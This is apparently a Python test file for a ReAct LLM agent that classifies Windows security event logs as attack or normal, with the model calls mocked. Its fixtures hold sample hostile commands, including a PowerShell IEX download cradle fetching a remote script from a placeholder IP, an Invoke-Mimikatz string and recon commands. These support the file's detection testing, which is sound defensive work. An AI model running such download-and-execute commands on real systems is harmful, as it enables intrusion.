"""
Test ReAct agent (core/react_agent.py) và chỗ nối vào analyze.py. Không gọi Ollama: requests.post được thay bằng
một chuỗi câu trả lời soạn sẵn. Chạy: .venv\\Scripts\\python.exe -m unittest discover -s tests
"""
import json
import os
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "core"))

import analyze as A  # noqa: E402
import react_agent as R  # noqa: E402


def ev(eid, ref, **data):
    return {"event_id": eid, "event_ref": ref, "time": "2026-11-22T08:00:00Z", "data": data}


BATCH = [ev(4688, "E1", NewProcessName=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            ParentProcessName=r"C:\Windows\System32\cmd.exe", CommandLine="powershell IEX (New-Object Net.WebClient)"
            ".DownloadString('http://203.0.113.5/a.ps1')", SubjectUserName="u1"),
         ev(4624, "E2", TargetUserName="u1", LogonType="2", IpAddress="-")]
ALERT = {"label": "ALERT", "detected_stages": ["PowerShell"], "evidence_refs": ["E1"], "reason": "tải mã từ xa"}


def step(action, query="", keep=False, refs=(), stages=(), reason="", thought="nghĩ"):
    return {"thought": thought, "action": action, "query": query, "keep_alert": keep,
            "malicious_event_refs": list(refs), "detected_stages": list(stages), "final_reason": reason}


class FakeOllama:
    """Trả lần lượt các câu trả lời soạn sẵn, ghi lại từng request."""

    def __init__(self, *contents):
        self.contents, self.calls = list(contents), []

    def __call__(self, url, json=None, **kwargs):
        self.calls.append(json)
        content = self.contents.pop(0)
        body = content if isinstance(content, str) else __import__("json").dumps(content, ensure_ascii=False)
        resp = mock.Mock()
        resp.raise_for_status = lambda: None
        resp.json = lambda: {"message": {"content": body}}
        return resp


class ToolTests(unittest.TestCase):
    """4 test công cụ của Lâm (29/11, bản gốc viết kiểu pytest nên `unittest discover` không chạy) -> chuyển sang unittest."""

    def test_tool_get_process_tree_and_base64_decode(self):
        import base64
        b64_cmd = base64.b64encode("Get-Process | Select-Object -First 5".encode("utf-16le")).decode("ascii")
        events = [{"event_ref": "E0001", "event_id": 4688, "time_created": "2026-11-29T10:00:00Z", "data": {
            "SubjectUserName": "NHAN-LAM",
            "ParentProcessName": r"C:\Users\ASUS\AppData\Local\Programs\Microsoft VS Code\Code.exe",
            "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "CommandLine": f"powershell.exe -NoProfile -EncodedCommand {b64_cmd}"}}]
        obs = R.tool_get_process_tree("powershell", events)
        self.assertIn("Code.exe", obs)
        self.assertIn("powershell.exe", obs)
        self.assertIn("[GIẢI MÃ BASE64]: Get-Process", obs)

    def test_tool_get_logon_history(self):
        events = [{"event_ref": "E0010", "event_id": 4625, "time_created": "2026-11-29T10:01:00Z",
                   "data": {"TargetUserName": "victim_boss", "LogonType": "3", "IpAddress": "192.168.1.99"}},
                  {"event_ref": "E0011", "event_id": 4624, "time_created": "2026-11-29T10:02:00Z",
                   "data": {"TargetUserName": "victim_boss", "LogonType": "3", "IpAddress": "192.168.1.99"}}]
        obs = R.tool_get_logon_history("victim_boss", events)
        self.assertIn("4624 (Thành công) = 1", obs)
        self.assertIn("4625 (Thất bại) = 1", obs)
        self.assertIn("192.168.1.99", obs)

    def test_tool_lookup_mitre_technique(self):
        obs = R.tool_lookup_mitre_technique("T1059.001 PowerShell")
        self.assertIn("T1059.001", obs)
        self.assertIn("Tiêu chí TẤN CÔNG (nhóm soạn)", obs)  # 03/12: ghi rõ tiêu chí do nhóm soạn
        self.assertIn("Tiêu chí BÌNH THƯỜNG (nhóm soạn)", obs)

    def test_execute_tool_call_dispatcher(self):
        events = [{"event_ref": "E0001", "event_id": 4688, "time_created": "2026-11-29T10:00:00Z",
                   "data": {"ParentProcessName": "explorer.exe", "NewProcessName": "cmd.exe", "CommandLine": "cmd.exe /c dir"}}]
        self.assertIn("Observation [get_process_tree", R.execute_tool_call("get_process_tree", "cmd.exe", events))
        self.assertIn("Observation [get_logon_history", R.execute_tool_call("get_logon_history", "admin", events))
        self.assertIn("T1003", R.execute_tool_call("lookup_mitre_technique", "T1003", events))


class ToolQueryTests(unittest.TestCase):
    """Lỗi thấy khi đo thật 03/12: Qwen ghi cả cú pháp hàm vào query, LLaMA truyền mã sự kiện làm query."""

    EVENTS = [ev(4688, "E1", NewProcessName=r"C:\Windows\System32\rundll32.exe", CommandLine="rundll32 x.dll,Run"),
              ev(4104, "E2", ScriptBlockText="Invoke-Mimikatz"),
              ev(4625, "E3", TargetUserName="victim", IpAddress="10.0.0.9", LogonType="3"),
              ev(4624, "E4", TargetUserName="victim", IpAddress="10.0.0.9", LogonType="3")]

    def test_tool_call_syntax_is_stripped_from_query(self):
        self.assertEqual(r"C:\Windows\System32\rundll32.exe",
                         R.clean_query(r"get_process_tree('C:\Windows\System32\rundll32.exe')"))
        self.assertEqual("powershell.exe", R.clean_query("get_process_tree(powershell.exe)"))
        self.assertEqual("victim", R.clean_query("victim"))

    def test_tools_find_events_by_event_id(self):
        tree = R.tool_get_process_tree("4104", self.EVENTS)
        self.assertIn("E2", tree)
        self.assertNotIn("E1", tree)
        logons = R.tool_get_logon_history("4625", self.EVENTS)
        self.assertIn("- E3", logons)
        self.assertNotIn("- E4", logons)

    def test_wrapped_query_still_matches(self):
        out = R.execute_tool_call("get_process_tree", "get_process_tree('rundll32.exe')", self.EVENTS)
        self.assertIn("query='rundll32.exe'", out)  # đã gỡ cú pháp hàm, không rơi về danh sách mặc định
        self.assertNotIn("E2", out)


class ReActLoopTests(unittest.TestCase):
    def run_react(self, fake, **kw):
        with mock.patch.object(R.requests, "post", fake):
            return R.run_react_investigation(BATCH, ALERT, "m", "http://x", context_events=BATCH, **kw)

    def test_tool_result_is_fed_back_before_final(self):
        fake = FakeOllama(step("get_process_tree", "powershell"),
                          step("final", keep=True, refs=["E1"], stages=["Ingress Tool Transfer"], reason="tải mã"))
        keep, why, trace = self.run_react(fake)
        self.assertTrue(keep)
        self.assertEqual(["get_process_tree"], [t["tool"] for t in trace if t.get("step") == "Action -> Observation"])
        last_msg = fake.calls[1]["messages"][-1]["content"]
        self.assertIn("Observation [get_process_tree", last_msg)  # kết quả tool được gửi lại ở lượt sau
        self.assertEqual(["Ingress Tool Transfer"], trace[-1]["detected_stages"])

    def test_repeated_identical_call_is_not_run_again(self):
        fake = FakeOllama(step("get_process_tree", "powershell"), step("get_process_tree", "get_process_tree('powershell')"),
                          step("final", keep=True, refs=["E1"], stages=["PowerShell"], reason="tải mã"))
        keep, _, trace = self.run_react(fake)
        self.assertTrue(keep)
        calls = [t for t in trace if t.get("step") == "Action -> Observation"]
        self.assertEqual([False, True], [t.get("duplicate", False) for t in calls])
        self.assertIn("đã gọi", fake.calls[2]["messages"][-1]["content"])

    def test_final_refs_must_exist_in_batch(self):
        fake = FakeOllama(step("final", keep=True, refs=["E99"], reason="ref lô khác"))
        keep, _, trace = self.run_react(fake)
        self.assertIsNone(keep)  # mô hình nói tấn công nhưng không chỉ ra ref của lô -> không kết luận được
        self.assertEqual([], trace[-1]["malicious_event_refs"])

    def test_max_steps_forces_final(self):
        final_only = {"thought": "đủ", "keep_alert": False, "malicious_event_refs": [], "detected_stages": [],
                      "final_reason": "bình thường"}
        fake = FakeOllama(step("get_process_tree", "cmd"), step("get_logon_history", "u1"), final_only)
        keep, _, trace = self.run_react(fake, max_steps=2)
        self.assertFalse(keep)
        self.assertEqual(3, len(fake.calls))
        self.assertNotIn("action", fake.calls[2]["format"]["properties"])  # lượt cuối chỉ được kết luận

    def test_bad_model_output_raises_instead_of_guessing(self):
        with self.assertRaises(ValueError):
            self.run_react(FakeOllama("không phải json"))

    def test_mitre_criteria_are_marked_as_team_written(self):
        out = R.tool_lookup_mitre_technique("T1069")
        self.assertIn("T1069", out)
        self.assertIn("nhóm soạn", out)


class OutputLimitTests(unittest.TestCase):
    def test_free_text_is_capped_in_schema_sent_to_ollama(self):
        """Thiếu maxLength thì mô hình 3B viết thought đến hết num_predict và JSON bị cắt (5/25 cuộc điều tra ngày 27/12)."""
        for model in (R.ReActStep, R.ReActFinalDecision):
            props = model.model_json_schema()["properties"]
            for field in ("thought", "final_reason"):
                self.assertEqual(R.MAX_THOUGHT_CHARS, props[field].get("maxLength"), (model.__name__, field))


class VerifyAlertTests(unittest.TestCase):
    def test_react_failure_is_recorded_then_self_check_runs(self):
        verdict = dict(ALERT)
        self_check = FakeOllama({"malicious_event_refs": ["E1"], "reason": "độc hại"})
        with mock.patch.object(R, "run_react_investigation", side_effect=RuntimeError("ollama sập")), \
                mock.patch.object(A.requests, "post", self_check), mock.patch.dict(os.environ, {"ENABLE_REACT_AGENT": "1"}):
            keep, _ = A.verify_alert(BATCH, verdict, "m")
        self.assertTrue(keep)
        self.assertIn("ollama sập", verdict["react_error"])
        self.assertEqual("self_check", verdict["second_opinion_method"])


    def test_unknown_batch_is_not_self_checked_when_react_fails(self):
        """Tự thẩm định cũ viết cho lô ALERT ('phân tích viên vừa kết luận là tấn công') -> không dùng cho UNKNOWN."""
        verdict = {"label": "UNKNOWN", "detected_stages": [], "evidence_refs": [], "reason": "chưa rõ"}
        self_check = FakeOllama({"malicious_event_refs": ["E1"], "reason": "độc hại"})
        with mock.patch.object(R, "run_react_investigation", side_effect=RuntimeError("ollama sập")), \
                mock.patch.object(A.requests, "post", self_check), mock.patch.dict(os.environ, {"ENABLE_REACT_AGENT": "1"}):
            so = A.second_opinion_step(verdict, BATCH, "m", BATCH, {"stages": [], "strong_stages": []})
        self.assertEqual("UNKNOWN", verdict["label"])
        self.assertEqual("error", so["method"])
        self.assertEqual([], self_check.calls)


def so_step(first_label, verify_result, rule_stages=(), strong=(), react_stages=("Malware Execution",), refs=None):
    """Chạy second_opinion_step với verify_alert giả (ReAct đã trả kết quả verify_result)."""
    v = {"label": first_label, "detected_stages": [], "evidence_refs": [], "reason": "vòng 1", "limitations": []}

    def fake_verify(batch, verdict, model, context_events=None):
        verdict.update(react_refs=list(refs if refs is not None else [batch[0]["event_ref"]]),
                       react_stages=list(react_stages), second_opinion_method="react")
        return verify_result, "ReAct: điều tra xong"

    findings = {"stages": list(rule_stages), "strong_stages": list(strong), "details": [], "evidence_refs": []}
    with mock.patch.object(A, "verify_alert", fake_verify), mock.patch.dict(os.environ, {"ENABLE_REACT_AGENT": "1"}):
        so = A.second_opinion_step(v, BATCH, "m", BATCH, findings)
    return v, so


class SecondOpinionStepTests(unittest.TestCase):
    def test_cleared_unknown_with_weak_rule_signals_stays_unknown(self):
        """C1: luật có tín hiệu yếu -> giữ UNKNOWN để combine_batch_results đưa vào REVIEW, không tự thành NORMAL."""
        v, so = so_step("UNKNOWN", False, rule_stages=["Weak: Encoded PowerShell"])
        self.assertEqual("UNKNOWN", v["label"])
        self.assertFalse(so["confirmed"])

    def test_cleared_unknown_without_rule_signals_becomes_normal(self):
        self.assertEqual("NORMAL", so_step("UNKNOWN", False)[0]["label"])

    def test_react_stages_are_grounded_like_pass_one(self):
        """I3: ReAct nói dò mật khẩu mà lô không có 4625 -> ground_verdict chặn, không thành ALERT."""
        v, _ = so_step("UNKNOWN", True, react_stages=["Password Brute Force (MITRE T1110)"])
        self.assertNotEqual("ALERT", v["label"])

    def test_inconclusive_react_leaves_label_unchanged(self):
        """I4: ReAct không chỉ ra được ref của lô -> giữ nguyên nhãn vòng 1 (ALERT vẫn ALERT)."""
        v, so = so_step("ALERT", None)
        self.assertEqual("ALERT", v["label"])
        self.assertIsNone(so["confirmed"])

    def test_confirmed_unknown_uses_react_stages_and_reason(self):
        v, _ = so_step("UNKNOWN", True)
        self.assertEqual("ALERT", v["label"])
        self.assertEqual(["Malware Execution"], v["detected_stages"])
        self.assertTrue(v["reason"].startswith("ReAct"))  # không ghép "vòng 1 chưa rõ ... (ReAct: tấn công)"


class GroundVerdictTests(unittest.TestCase):
    """ground_verdict chặn kết luận bịa, nhưng không được xoá trinh sát / dò tài khoản có thật (audit L1)."""

    def check(self, stage, batch):
        v = A.BatchVerdict(detected_stages=[stage], evidence_refs=["E1"], reason="x", label="ALERT", limitations=[])
        return A.ground_verdict(v, batch).label

    def test_group_enumeration_by_lolbin_is_real_recon(self):
        net1 = [ev(4799, "E1", CallerProcessName=r"C:\Windows\System32\net1.exe", TargetUserName="Administrators")]
        self.assertEqual("ALERT", self.check("Reconnaissance (MITRE T1069)", net1))

    def test_group_enumeration_by_installed_app_is_not_recon(self):
        app = [ev(4799, "E1", CallerProcessName=r"C:\Program Files\App\app.exe", TargetUserName="Administrators")]
        self.assertEqual("NORMAL", self.check("Reconnaissance", app))

    def test_recon_inside_classic_powershell_host_application(self):
        ps = [ev(400, "E1", HostApplication="powershell.exe -c whoami /all")]
        self.assertEqual("ALERT", self.check("Discovery", ps))

    def test_t1110_stage_without_failed_logons_is_removed(self):
        self.assertEqual("NORMAL", self.check("Credential Access (MITRE T1110)", [ev(4624, "E1", TargetUserName="u")]))

    def test_recon_must_be_in_cited_events(self):
        """4799 do powershell.exe nằm trong lô nhưng AI trích dẫn sự kiện khác -> không đủ để giữ kết luận trinh sát."""
        batch = [ev(4624, "E1", TargetUserName="u"),
                 ev(4799, "E2", CallerProcessName=r"C:\Windows\System32\WindowsPowerShell1.0\powershell.exe")]
        self.assertEqual("NORMAL", self.check("Reconnaissance", batch))

    def test_blank_password_enumeration_is_not_brute_force(self):
        self.assertEqual("ALERT", self.check("Blank Password Enumeration", [ev(4797, "E1", TargetUserName="u")]))
        self.assertEqual("NORMAL", self.check("Password Brute Force (MITRE T1110)", [ev(4625, "E1", TargetUserName="u")]))


class AnalyzeCaseReActTests(unittest.TestCase):
    def run_case(self, first_label, keep, react_on="1"):
        xml = ("<Events><Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='p'/>"
               "<EventID>4688</EventID><TimeCreated SystemTime='2026-11-22T08:00:00.0000000Z'/><EventRecordID>1"
               "</EventRecordID><Channel>Security</Channel><Computer>PC</Computer></System><EventData>"
               "<Data Name='NewProcessName'>C:\\Users\\Public\\x.exe</Data><Data Name='CommandLine'>x.exe</Data>"
               "</EventData></Event></Events>")

        def fake_batch(batch, model, prompt, schema):
            return ({"label": first_label, "detected_stages": [], "evidence_refs": [], "reason": "chưa rõ",
                     "limitations": []}, {})

        def fake_verify(batch, verdict, model, context_events=None):
            verdict["react_refs"], verdict["react_stages"] = [batch[0]["event_ref"]], ["Malware Execution"]
            verdict["second_opinion_method"] = "react"
            return keep, "điều tra xong"

        with tempfile.TemporaryDirectory() as d:
            Path(d, "c1").mkdir()
            Path(d, "c1", "security.xml").write_text(xml, encoding="utf-8")
            with mock.patch.object(A, "analyze_batch", fake_batch), mock.patch.object(A, "verify_alert", fake_verify), \
                    mock.patch.object(A, "BASE", Path(d)), mock.patch.dict(os.environ, {"ENABLE_REACT_AGENT": react_on}):
                return A.analyze_case("c1", "qwen", data_dir=d)

    def test_unknown_batch_confirmed_by_react_becomes_alert(self):
        r = self.run_case("UNKNOWN", keep=True)
        v = r["batch_results"][0]["verdict"]
        self.assertEqual("ALERT", v["label"])
        self.assertEqual(["Malware Execution"], v["detected_stages"])
        self.assertEqual("react", r["batch_results"][0]["second_opinion"]["method"])

    def test_unknown_batch_cleared_by_react_becomes_normal(self):
        self.assertEqual("NORMAL", self.run_case("UNKNOWN", keep=False)["batch_results"][0]["verdict"]["label"])

    def test_unknown_left_alone_when_react_off(self):
        self.assertEqual("UNKNOWN", self.run_case("UNKNOWN", keep=True, react_on="0")["batch_results"][0]["verdict"]["label"])


if __name__ == "__main__":
    unittest.main()
